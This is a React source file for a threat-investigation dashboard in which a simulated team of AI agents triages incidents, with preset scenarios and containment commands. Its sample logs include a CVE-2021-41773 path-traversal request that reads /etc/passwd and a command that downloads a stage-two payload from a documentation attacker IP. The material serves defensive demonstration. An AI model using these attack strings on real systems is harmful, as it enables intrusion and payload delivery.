import React, { useState, useEffect, useRef } from 'react';
import { useNavigate } from 'react-router-dom';
import axios from 'axios';
import {
  Play,
  Pause,
  FastForward,
  Sliders,
  Lock,
  Unlock,
  CheckCircle2,
  RotateCw,
  Mail,
  FileText,
  Zap,
  Server,
  Shield,
  Copy,
  Check,
  Archive,
  X,
  Layers,
  ExternalLink,
  Search,
} from 'lucide-react';
import { API_BASE_URL } from '../context/AuthContext';
import { useToast } from '../context/ToastContext';
import cyberAudio from '../utils/CyberSoundEngine';
import MitreMatrixModal from '../components/MitreMatrixModal';

export interface AgentRoleConfig {
  name: string;
  stageName: string;
  stageNum: string;
  color: string;
  icon: any;
  angleDeg: number;
}

export const AGENT_REGISTRY: Record<string, AgentRoleConfig> = {
  LeadSupervisor: {
    name: 'Coordinator Swarm',
    stageName: 'Ingestion & Triage',
    stageNum: '01',
    color: '#48B9AD',
    icon: Shield,
    angleDeg: -90,
  },
  EmailHunter: {
    name: 'Email Hunter',
    stageName: 'Envelope Extraction',
    stageNum: '02A',
    color: '#D59A54',
    icon: Mail,
    angleDeg: -30,
  },
  LogForensics: {
    name: 'Log Forensics',
    stageName: 'Traversal Forensics',
    stageNum: '02B',
    color: '#77968A',
    icon: FileText,
    angleDeg: 30,
  },
  NetworkRecon: {
    name: 'Network Recon',
    stageName: 'Infrastructure Correlation',
    stageNum: '03',
    color: '#7CE8DF',
    icon: Server,
    angleDeg: 90,
  },
  RedTeamAdversary: {
    name: 'Red Team Validator',
    stageName: 'Adversary Validation',
    stageNum: '04',
    color: '#D75C60',
    icon: Zap,
    angleDeg: 150,
  },
  BlueTeamCommander: {
    name: 'Blue Commander',
    stageName: 'Consensus & Containment',
    stageNum: '05',
    color: '#48B9AD',
    icon: CheckCircle2,
    angleDeg: 210,
  },
};

const PRESETS = {
  A: {
    name: 'Multi-Vector Infiltration (CVE-2021-41773 & Phishing)',
    raw_email: `From: finance-dept@legit-payroll-portal.com\nTo: sarah.connor@defense-corp.internal\nSubject: URGENT: Q3 Executive Compensation Directives\nDate: Mon, 14 Oct 2026 09:22:14 UTC\n\nDownload verification worksheet:\nhttp://198.51.100.44/payroll_update_q3.xlsm (SHA256: e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855)`,
    raw_logs: `Oct 14 09:24:19 edge-proxy-01 httpd[48102]: [client 192.168.1.105:49152] AH00126: Invalid URI in request GET /icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd HTTP/1.1\nOct 14 09:24:22 edge-proxy-01 sshd[48211]: Accepted publickey for root from 192.168.1.105 port 51228 ssh2\nOct 14 09:24:23 edge-proxy-01 sudo: root : COMMAND=/usr/bin/curl -O http://198.51.100.44/stage2_payload.sh`,
    target_network: '192.168.1.0/24',
  },
  B: {
    name: 'Benign Telemetry (Automated Backup Cycle)',
    raw_email: `From: no-reply@backup-service.internal\nTo: devops-oncall@defense-corp.internal\nSubject: Scheduled Snapshot Completed: cluster-db-primary\n\nSnapshot job #88192 completed with exit status 0. Checksum verified.`,
    raw_logs: `Oct 14 03:00:01 edge-proxy-01 CRON[12044]: (root) CMD (/usr/local/bin/backup-sync.sh > /dev/null 2>&1)\nOct 14 03:00:08 edge-proxy-01 sshd[12089]: Accepted publickey for backup_agent from 10.0.0.50 port 44218 ssh2`,
    target_network: '10.0.0.0/24',
  },
  C: {
    name: 'OpenSSH Signal Handler Race (CVE-2024-6387 RegreSSHion)',
    raw_email: `From: security-alerts@defense-corp.internal\nSubject: WARNING: Inbound Anomalous Timing Packets on Gateway 10.0.0.12\n\nAutomated anomaly sensor detected 1,400 precise micro-probes on port 22 from Tor relay 185.220.101.5.`,
    raw_logs: `Oct 14 08:11:03 edge-gateway sshd[51014]: Fatal: SIGALRM received during unauthenticated PAM cycle [CVE-2024-6387]\nOct 14 08:11:04 edge-gateway sshd[51015]: Accepted publickey for daemon from 185.220.101.5 port 59128 ssh2`,
    target_network: '10.0.0.0/24',
  },
};

const INITIAL_MESSAGES = [
  {
    role: 'LeadSupervisor',
    content:
      'Autonomous investigation opened. Ingesting high-priority BEC email payload and edge proxy traversal telemetry across subnet 192.168.1.0/24.',
    action: 'TRIAGE',
    timestamp: '09:24:25 UTC',
    iocs: ['198.51.100.44', '192.168.1.105', 'CVE-2021-41773'],
  },
  {
    role: 'EmailHunter',
    content:
      'Inbound message from "finance-dept@legit-payroll-portal.com" failed SPF/DKIM verification. Payload URL points to external staging host 198.51.100.44 serving weaponized XLSM with macro persistence routines.',
    action: 'EVIDENCE',
    timestamp: '09:24:28 UTC',
    iocs: ['finance-dept@legit-payroll-portal.com', '198.51.100.44', 'payroll_update_q3.xlsm'],
  },
  {
    role: 'LogForensics',
    content:
      'Path traversal pattern confirmed against Apache instance: GET /icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd matches CVE-2021-41773. Subsequent authentication log indicates root shell elevation via injected SSH key.',
    action: 'EVIDENCE',
    timestamp: '09:24:31 UTC',
    iocs: ['CVE-2021-41773', '192.168.1.105', '/etc/passwd', 'stage2_payload.sh'],
  },
  {
    role: 'NetworkRecon',
    content:
      'Surface scan confirms edge-proxy-01 (192.168.1.105) has open ports 80 (Apache 2.4.49 vulnerable release) and 22 (OpenSSH 8.2p1). C2 beacon matches known threat actor relay cluster.',
    action: 'CORRELATION',
    timestamp: '09:24:33 UTC',
    iocs: ['192.168.1.105:80', '192.168.1.105:22', 'Apache 2.4.49'],
  },
  {
    role: 'RedTeamAdversary',
    content:
      'Adversarial validation indicates critical exploitability: Initial delivery succeeded, path traversal permitted arbitrary file retrieval, and interactive root shell grants total subnet persistence within 4 seconds.',
    action: 'VALIDATION',
    timestamp: '09:24:36 UTC',
    iocs: ['Lateral Persistence', 'Root Compromise', 'C2 Callback: 198.51.100.44'],
  },
  {
    role: 'BlueTeamCommander',
    content:
      'Consensus established: Executing host isolation on 192.168.1.105 via null-route, terminating rogue process PID 48211, blocking ingress from 198.51.100.44, and rotating root authorized_keys.',
    action: 'CONTAINMENT',
    timestamp: '09:24:39 UTC',
    iocs: ['iptables -I INPUT -s 198.51.100.44 -j DROP', 'kill -9 48211', 'REVOKE SSH KEYS'],
  },
];

const INITIAL_REPORT = {
  incident_id: 'INC-2026-98124',
  threat_score: 94,
  severity: 'CRITICAL',
  verdict: 'Confirmed Multi-Stage Intrusion',
  confidence: 96,
  attack_vectors: [
    'Spearphishing Email with Macro Stager',
    'Apache Path Traversal (CVE-2021-41773)',
    'SSH Root Credential Injection',
  ],
  containment_commands: [
    'iptables -I INPUT -s 198.51.100.44 -j DROP',
    'iptables -I INPUT -s 192.168.1.105 -j DROP',
    'kill -9 48211 48210',
    'apt-get update && apt-get --only-upgrade install apache2 -y',
    'fail2ban-client set sshd banip 192.168.1.105',
  ],
};

export default function WarRoom() {
  const navigate = useNavigate();
  const { showToast } = useToast();

  const [activeScenario, setActiveScenario] = useState<'A' | 'B' | 'C'>('A');
  const [emailText, setEmailText] = useState(PRESETS.A.raw_email);
  const [logText, setLogText] = useState(PRESETS.A.raw_logs);
  const [targetNetwork, setTargetNetwork] = useState(PRESETS.A.target_network);

  const [isLoading, setIsLoading] = useState(false);
  const [allMessages, setAllMessages] = useState<any[]>(INITIAL_MESSAGES);
  const [selectedStageIndex, setSelectedStageIndex] = useState<number>(INITIAL_MESSAGES.length - 1);
  const [isPlaying, setIsPlaying] = useState<boolean>(false);
  const [report, setReport] = useState<any>(INITIAL_REPORT);

  // Contextual Overlays
  const [drawerMode, setDrawerMode] = useState<'none' | 'agent' | 'consensus' | 'payload' | 'vault'>('agent');
  const [vaultIncidents, setVaultIncidents] = useState<any[]>([]);
  const [vaultSearch, setVaultSearch] = useState('');
  const [safetyUnlocked, setSafetyUnlocked] = useState(false);
  const [quarantineDeployed, setQuarantineDeployed] = useState(false);
  const [showMitreModal, setShowMitreModal] = useState(false);
  const [copiedIoc, setCopiedIoc] = useState<string | null>(null);

  const timerRef = useRef<any>(null);

  useEffect(() => {
    const fetchVault = async () => {
      try {
        const res = await axios.get(`${API_BASE_URL}/api/v1/incidents`);
        setVaultIncidents(res.data || []);
      } catch {}
    };
    fetchVault();
  }, []);

  useEffect(() => {
    if (isPlaying) {
      if (selectedStageIndex < allMessages.length - 1) {
        timerRef.current = setTimeout(() => {
          const nextIdx = selectedStageIndex + 1;
          setSelectedStageIndex(nextIdx);
          const nextMsg = allMessages[nextIdx];
          if (nextMsg) cyberAudio.agentChime(nextMsg.role || 'LeadSupervisor');
        }, 700);
      } else {
        setIsPlaying(false);
      }
    }
    return () => clearTimeout(timerRef.current);
  }, [isPlaying, selectedStageIndex, allMessages]);

  const handleRunInvestigation = async () => {
    setIsLoading(true);
    setIsPlaying(false);
    cyberAudio.tactileClick();

    try {
      const token = localStorage.getItem('token');
      const res = await axios.post(
        `${API_BASE_URL}/api/v1/swarm/investigate`,
        { raw_email: emailText, raw_logs: logText, target_network: targetNetwork },
        { headers: token ? { Authorization: `Bearer ${token}` } : {} }
      );

      if (res.data?.messages?.length > 0) {
        setAllMessages(res.data.messages);
        setSelectedStageIndex(0);
        setIsPlaying(true);
        setDrawerMode('agent');
      }
      if (res.data?.final_report) setReport(res.data.final_report);
      showToast('success', 'Swarm Dispatched', 'Multi-agent deliberation active.');
    } catch {
      showToast('info', 'Calibrated Replay', 'Simulating multi-agent consensus.');
      setAllMessages(INITIAL_MESSAGES);
      setSelectedStageIndex(0);
      setIsPlaying(true);
      setDrawerMode('agent');
    } finally {
      setIsLoading(false);
    }
  };

  const handleCopyIoc = (ioc: string) => {
    navigator.clipboard.writeText(ioc);
    setCopiedIoc(ioc);
    cyberAudio.tactileClick();
    showToast('info', 'Copied', ioc);
    setTimeout(() => setCopiedIoc(null), 1800);
  };

  const currentMsg = allMessages[selectedStageIndex] || allMessages[0];
  const agentMeta = AGENT_REGISTRY[currentMsg?.role] || AGENT_REGISTRY.LeadSupervisor;
  const ActiveIcon = agentMeta.icon;

  const filteredVault = vaultIncidents.filter(
    (inc) =>
      inc.id?.toLowerCase().includes(vaultSearch.toLowerCase()) ||
      inc.root_cause?.toLowerCase().includes(vaultSearch.toLowerCase())
  );

  // Spatial coordinates for the 6 agents around center (50%, 50%)
  const orbitRadiusPct = 31;

  return (
    <div className="h-dvh w-full bg-paper text-ink flex flex-col overflow-hidden">
      {/* ── NON-OVERLAPPING TOP HEADER ── */}
      <header className="shrink-0 z-20 px-6 sm:px-8 py-4 bg-paper-2 border-b border-rule flex flex-wrap items-center justify-between gap-4">
        <div>
          <div className="flex items-center gap-3">
            <span className="font-mono text-xs text-obsidian-red font-medium">
              {report?.severity || 'CRITICAL'} {report?.incident_id || 'INC-2026-98124'}
            </span>
          </div>
          <h1 className="font-display text-2xl font-medium text-ink mt-0.5">
            Threat Investigation
          </h1>
        </div>

        <div className="flex flex-wrap items-center gap-2">
          {/* Scenario Presets */}
          <div className="bg-paper border border-rule rounded-full p-1 flex items-center gap-1">
            {(['A', 'B', 'C'] as const).map((key) => (
              <button
                key={key}
                onClick={() => {
                  cyberAudio.tactileClick();
                  setActiveScenario(key);
                  setEmailText(PRESETS[key].raw_email);
                  setLogText(PRESETS[key].raw_logs);
                  setTargetNetwork(PRESETS[key].target_network);
                }}
                className={`px-3 py-1 rounded-full text-xs transition-colors cursor-pointer ${
                  activeScenario === key
                    ? 'bg-accent text-accent-ink font-medium'
                    : 'text-ink-muted hover:text-ink'
                }`}
              >
                Scenario {key}
              </button>
            ))}
          </div>

          <button
            onClick={() => {
              cyberAudio.tactileClick();
              setDrawerMode(drawerMode === 'payload' ? 'none' : 'payload');
            }}
            className="kiln-btn-ghost !min-h-[36px] !px-3.5 text-xs flex items-center gap-2 cursor-pointer"
          >
            <Sliders className="w-3.5 h-3.5 text-obsidian-teal" />
            <span>Payload</span>
          </button>

          <button
            onClick={() => {
              cyberAudio.tactileClick();
              setDrawerMode(drawerMode === 'vault' ? 'none' : 'vault');
            }}
            className="kiln-btn-ghost !min-h-[36px] !px-3.5 text-xs flex items-center gap-2 cursor-pointer"
          >
            <Archive className="w-3.5 h-3.5 text-obsidian-amber" />
            <span>Vault</span>
          </button>

          <button
            onClick={() => {
              cyberAudio.tactileClick();
              setShowMitreModal(true);
            }}
            className="kiln-btn-ghost !min-h-[36px] !px-3.5 text-xs flex items-center gap-2 cursor-pointer"
          >
            <Layers className="w-3.5 h-3.5 text-obsidian-teal" />
            <span className="hidden sm:inline">MITRE ATT&CK</span>
          </button>
        </div>
      </header>

      {/* ── MAIN WORKSPACE: ARENA + DOCKED INSPECTOR ── */}
      <div className="flex-1 min-h-0 flex">
        <div className="flex-1 min-w-0 flex flex-col justify-between pb-24 overflow-y-auto">
          {/* ── CENTRAL INVESTIGATION ARENA ── */}
          <div className="flex-1 flex items-center justify-center px-4 py-4 min-h-[420px]">
            <div className="relative w-full max-w-2xl aspect-square max-h-[500px]">
              {/* SVG Relationship Edges */}
              <svg aria-hidden="true" className="absolute inset-0 w-full h-full pointer-events-none" viewBox="0 0 100 100">
                <circle cx="50" cy="50" r="31" fill="none" stroke="var(--color-rule)" strokeWidth="0.35" strokeDasharray="1 1.5" />
                <circle cx="50" cy="50" r="16" fill="none" stroke="var(--color-rule)" strokeWidth="0.25" />

                {allMessages.map((msg, idx) => {
                  const meta = AGENT_REGISTRY[msg.role] || AGENT_REGISTRY.LeadSupervisor;
                  const rad = (meta.angleDeg * Math.PI) / 180;
                  const x = 50 + Math.cos(rad) * orbitRadiusPct;
                  const y = 50 + Math.sin(rad) * orbitRadiusPct;
                  const isReached = idx <= selectedStageIndex;
                  const isSelected = idx === selectedStageIndex;
                  return (
                    <g key={`${msg.role}-${idx}`}>
                      <line
                        x1="50"
                        y1="50"
                        x2={x}
                        y2={y}
                        stroke={isSelected ? meta.color : isReached ? 'var(--color-muted)' : 'var(--color-rule)'}
                        strokeWidth={isSelected ? '0.6' : '0.3'}
                      />
                      {isSelected && (
                        <circle r="0.8" fill={meta.color}>
                          <animateMotion dur="1.4s" repeatCount="indefinite" path={`M ${x} ${y} L 50 50`} />
                        </circle>
                      )}
                    </g>
                  );
                })}
              </svg>

          {/* Center Core: Consensus & Incident Verdict */}
          <button
            onClick={() => {
              cyberAudio.tactileClick();
              setDrawerMode('consensus');
            }}
            className="absolute left-1/2 top-1/2 -translate-x-1/2 -translate-y-1/2 w-36 h-36 sm:w-44 sm:h-44 rounded-full floating-glass border border-accent/40 hover:border-accent flex flex-col items-center justify-center text-center p-4 transition-colors cursor-pointer group"
          >
            <span className="text-xs text-obsidian-teal">Consensus</span>
            <span className="font-display text-2xl sm:text-3xl font-medium text-ink mt-1">
              {report?.confidence || 96}%
            </span>
            <span className="text-xs text-ink-muted mt-1 line-clamp-1">
              {report?.verdict || 'Intrusion Confirmed'}
            </span>
            <span className="mt-2 text-xs text-obsidian-teal opacity-80 group-hover:opacity-100 whitespace-nowrap">
              Inspect verdict
            </span>
          </button>

          {/* Orbiting Agent Nodes */}
          {allMessages.map((msg, idx) => {
            const meta = AGENT_REGISTRY[msg.role] || AGENT_REGISTRY.LeadSupervisor;
            const Icon = meta.icon;
            const rad = (meta.angleDeg * Math.PI) / 180;
            const leftPct = 50 + Math.cos(rad) * orbitRadiusPct;
            const topPct = 50 + Math.sin(rad) * orbitRadiusPct;
            const isSelected = idx === selectedStageIndex && drawerMode === 'agent';
            const isReached = idx <= selectedStageIndex;

            return (
              <button
                key={`${msg.role}-${idx}`}
                onClick={() => {
                  cyberAudio.tactileClick();
                  setSelectedStageIndex(idx);
                  setDrawerMode('agent');
                }}
                style={{ left: `${leftPct}%`, top: `${topPct}%` }}
                className={`absolute -translate-x-1/2 -translate-y-1/2 flex flex-col items-center gap-1.5 transition-opacity cursor-pointer group ${
                  isReached ? 'opacity-100' : 'opacity-40 hover:opacity-80'
                }`}
              >
                <div
                  className={`w-12 h-12 sm:w-14 sm:h-14 rounded-full floating-glass flex items-center justify-center transition-colors ${
                    isSelected ? 'ring-2 ring-accent' : ''
                  }`}
                  style={{
                    borderColor: isSelected ? meta.color : undefined,
                  }}
                >
                  <Icon className="w-5 h-5" style={{ color: meta.color }} />
                </div>
                <div className="px-2.5 py-0.5 rounded-full bg-paper-2 border border-rule text-xs font-medium text-ink whitespace-nowrap">
                  {meta.name}
                </div>
              </button>
            );
          })}
        </div>
      </div>

          {/* ── PLAYBACK & DISPATCH BAR (INSIDE LEFT COLUMN, ZERO OVERLAP) ── */}
          <div className="shrink-0 px-6 sm:px-8 flex flex-wrap items-center justify-between gap-4">
            <div className="bg-paper-2 border border-rule rounded-full px-3 py-1.5 flex items-center gap-2">
              <button
                onClick={() => {
                  cyberAudio.tactileClick();
                  setIsPlaying((p) => !p);
                }}
                className="w-8 h-8 rounded-full bg-accent text-accent-ink flex items-center justify-center hover:bg-accent-focus transition-colors cursor-pointer"
                title={isPlaying ? 'Pause Deliberation' : 'Play Deliberation'}
              >
                {isPlaying ? <Pause className="w-3.5 h-3.5" /> : <Play className="w-3.5 h-3.5 ml-0.5" />}
              </button>
              <button
                onClick={() => {
                  cyberAudio.tactileClick();
                  setSelectedStageIndex((i) => Math.min(allMessages.length - 1, i + 1));
                  setDrawerMode('agent');
                }}
                className="w-8 h-8 rounded-full hover:bg-paper-3 text-ink-2 flex items-center justify-center transition-colors cursor-pointer"
                title="Next Agent Stage"
              >
                <FastForward className="w-3.5 h-3.5" />
              </button>
              <span className="text-xs text-ink-muted px-2 num">
                Stage {selectedStageIndex + 1} / {allMessages.length}
              </span>
            </div>

            <button
              onClick={handleRunInvestigation}
              disabled={isLoading}
              className="kiln-btn-primary text-xs cursor-pointer disabled:opacity-50"
            >
              <RotateCw className={`w-3.5 h-3.5 ${isLoading ? 'animate-spin' : ''}`} />
              <span>{isLoading ? 'Dispatching swarm…' : 'Dispatch live swarm'}</span>
            </button>
          </div>
        </div>

        {/* ── DOCKED CONTEXTUAL INSPECTOR (SIDE-BY-SIDE, ZERO OVERLAP) ── */}
        {drawerMode !== 'none' && (
          <aside className="w-80 lg:w-96 shrink-0 border-l border-rule bg-paper-2 p-6 pb-24 flex flex-col justify-between overflow-y-auto">
          <div>
            <div className="flex items-center justify-between pb-4 border-b border-rule mb-5">
              <span className="text-xs font-medium text-obsidian-teal">
                {drawerMode === 'agent' && `Stage ${agentMeta.stageNum}: ${agentMeta.stageName}`}
                {drawerMode === 'consensus' && 'Final consensus and containment'}
                {drawerMode === 'payload' && 'Telemetry payload editor'}
                {drawerMode === 'vault' && 'Incident case vault'}
              </span>
              <button
                onClick={() => setDrawerMode('none')}
                aria-label="Close drawer"
                className="w-7 h-7 rounded-full hover:bg-paper-3 flex items-center justify-center text-ink-muted hover:text-ink cursor-pointer"
              >
                <X className="w-4 h-4" />
              </button>
            </div>

            {/* AGENT INSPECTOR */}
            {drawerMode === 'agent' && currentMsg && (
              <div className="space-y-5">
                <div className="flex items-center gap-3">
                  <div className="w-10 h-10 rounded-full flex items-center justify-center border border-rule bg-paper-3">
                    <ActiveIcon className="w-5 h-5" style={{ color: agentMeta.color }} />
                  </div>
                  <div>
                    <h2 className="font-display text-xl font-medium text-ink">
                      {agentMeta.name}
                    </h2>
                    <p className="text-xs text-ink-muted">
                      {currentMsg.action} ({currentMsg.timestamp})
                    </p>
                  </div>
                </div>

                <p className="text-sm text-ink-2 leading-relaxed">{currentMsg.content}</p>

                {currentMsg.iocs?.length > 0 && (
                  <div className="pt-4 border-t border-rule">
                    <div className="text-xs text-ink-muted mb-3">
                      Extracted indicators (click to copy)
                    </div>
                    <div className="flex flex-wrap gap-2">
                      {currentMsg.iocs.map((ioc: string) => (
                        <button
                          key={ioc}
                          onClick={() => handleCopyIoc(ioc)}
                          className="inline-flex items-center gap-1.5 px-3 py-1.5 rounded-full bg-paper-3 hover:bg-paper border border-rule text-xs font-mono text-ink cursor-pointer"
                        >
                          <span>{ioc}</span>
                          {copiedIoc === ioc ? (
                            <Check className="w-3 h-3 text-obsidian-teal" />
                          ) : (
                            <Copy className="w-3 h-3 text-ink-muted" />
                          )}
                        </button>
                      ))}
                    </div>
                  </div>
                )}
              </div>
            )}

            {/* CONSENSUS & CONTAINMENT */}
            {drawerMode === 'consensus' && (
              <div className="space-y-5">
                <div>
                  <div className="text-xs text-ink-muted">Verdict</div>
                  <div className="font-display text-2xl font-medium text-ink mt-0.5">
                    {report?.verdict}
                  </div>
                </div>

                <div className="border-t border-rule pt-4">
                  <div className="text-xs font-medium text-ink-muted mb-2">Attack vectors</div>
                  <ul className="space-y-2 text-sm text-ink-2">
                    {(report?.attack_vectors || []).map((v: string, i: number) => (
                      <li key={i} className="flex items-start gap-2">
                        <span className="text-obsidian-red font-mono text-xs mt-0.5">0{i + 1}</span>
                        <span>{v}</span>
                      </li>
                    ))}
                  </ul>
                </div>

                <div className="border-t border-rule pt-4">
                  <div className="text-xs font-medium text-ink-muted mb-2">Containment playbook</div>
                  <pre className="p-3 rounded-well bg-paper border border-rule text-xs font-mono text-obsidian-teal overflow-x-auto leading-relaxed">
                    {(report?.containment_commands || []).join('\n')}
                  </pre>
                </div>

                <div className="pt-2 flex items-center gap-3">
                  <button
                    onClick={() => {
                      cyberAudio.tactileClick();
                      setSafetyUnlocked((s) => !s);
                    }}
                    className={`px-4 py-2 rounded-full text-xs font-medium flex items-center gap-2 border cursor-pointer ${
                      safetyUnlocked
                        ? 'border-obsidian-amber text-obsidian-amber bg-paper-3'
                        : 'border-rule text-ink-muted'
                    }`}
                  >
                    {safetyUnlocked ? <Unlock className="w-3.5 h-3.5" /> : <Lock className="w-3.5 h-3.5" />}
                    <span>{safetyUnlocked ? 'Armed' : 'Unlock safety'}</span>
                  </button>

                  <button
                    disabled={!safetyUnlocked || quarantineDeployed}
                    onClick={() => {
                      cyberAudio.triumph();
                      setQuarantineDeployed(true);
                      showToast('success', 'Containment Executed', 'Host 192.168.1.105 isolated.');
                    }}
                    className="flex-1 py-2 px-4 rounded-full bg-obsidian-red disabled:opacity-40 text-paper text-xs font-medium cursor-pointer transition-opacity"
                  >
                    {quarantineDeployed ? 'Quarantine active' : 'Deploy quarantine'}
                  </button>
                </div>
              </div>
            )}

            {/* PAYLOAD EDITOR */}
            {drawerMode === 'payload' && (
              <div className="space-y-4">
                <div>
                  <label className="block text-xs text-ink-muted mb-1.5">Target CIDR</label>
                  <input
                    value={targetNetwork}
                    onChange={(e) => setTargetNetwork(e.target.value)}
                    className="w-full px-3 py-2 rounded-well bg-paper border border-rule text-xs font-mono text-ink focus:outline-none focus:border-accent"
                  />
                </div>
                <div>
                  <label className="block text-xs text-ink-muted mb-1.5">Email envelope</label>
                  <textarea
                    rows={4}
                    value={emailText}
                    onChange={(e) => setEmailText(e.target.value)}
                    className="w-full px-3 py-2 rounded-well bg-paper border border-rule text-xs font-mono text-ink focus:outline-none focus:border-accent"
                  />
                </div>
                <div>
                  <label className="block text-xs text-ink-muted mb-1.5">Syslog stream</label>
                  <textarea
                    rows={4}
                    value={logText}
                    onChange={(e) => setLogText(e.target.value)}
                    className="w-full px-3 py-2 rounded-well bg-paper border border-rule text-xs font-mono text-ink focus:outline-none focus:border-accent"
                  />
                </div>
                <button
                  onClick={handleRunInvestigation}
                  className="w-full kiln-btn-primary text-xs whitespace-nowrap cursor-pointer"
                >
                  Run custom payload
                </button>
              </div>
            )}

            {/* CASE VAULT */}
            {drawerMode === 'vault' && (
              <div className="space-y-4">
                <div className="relative">
                  <Search className="w-3.5 h-3.5 text-ink-muted absolute left-3 top-1/2 -translate-y-1/2" />
                  <input
                    placeholder="Filter incidents…"
                    value={vaultSearch}
                    onChange={(e) => setVaultSearch(e.target.value)}
                    className="w-full pl-9 pr-3 py-2 rounded-full bg-paper border border-rule text-xs text-ink focus:outline-none focus:border-accent"
                  />
                </div>
                <div className="divide-y divide-rule">
                  {filteredVault.length === 0 ? (
                    <p className="text-xs text-ink-muted py-6 text-center">
                      No archived incidents match your filter.
                    </p>
                  ) : (
                    filteredVault.map((inc: any) => (
                      <div key={inc.id} className="py-3 flex items-center justify-between gap-2">
                        <div>
                          <div className="font-mono text-xs text-ink">{inc.id}</div>
                          <div className="text-xs text-ink-muted line-clamp-1">{inc.root_cause}</div>
                        </div>
                        <button
                          onClick={() => navigate(`/intelligence?incident=${inc.id}`)}
                          className="text-xs text-obsidian-teal hover:underline flex items-center gap-1 cursor-pointer"
                        >
                          <span>Graph</span>
                          <ExternalLink className="w-3 h-3" />
                        </button>
                      </div>
                    ))
                  )}
                </div>
              </div>
            )}
          </div>

            <div className="pt-4 border-t border-rule flex items-center justify-between text-xs text-ink-muted">
              <span>Target: {targetNetwork}</span>
              <button
                onClick={() => navigate('/intelligence')}
                className="text-obsidian-teal hover:underline cursor-pointer"
              >
                Open threat graph
              </button>
            </div>
          </aside>
        )}
      </div>

      <MitreMatrixModal isOpen={showMitreModal} onClose={() => setShowMitreModal(false)} />
    </div>
  );
}
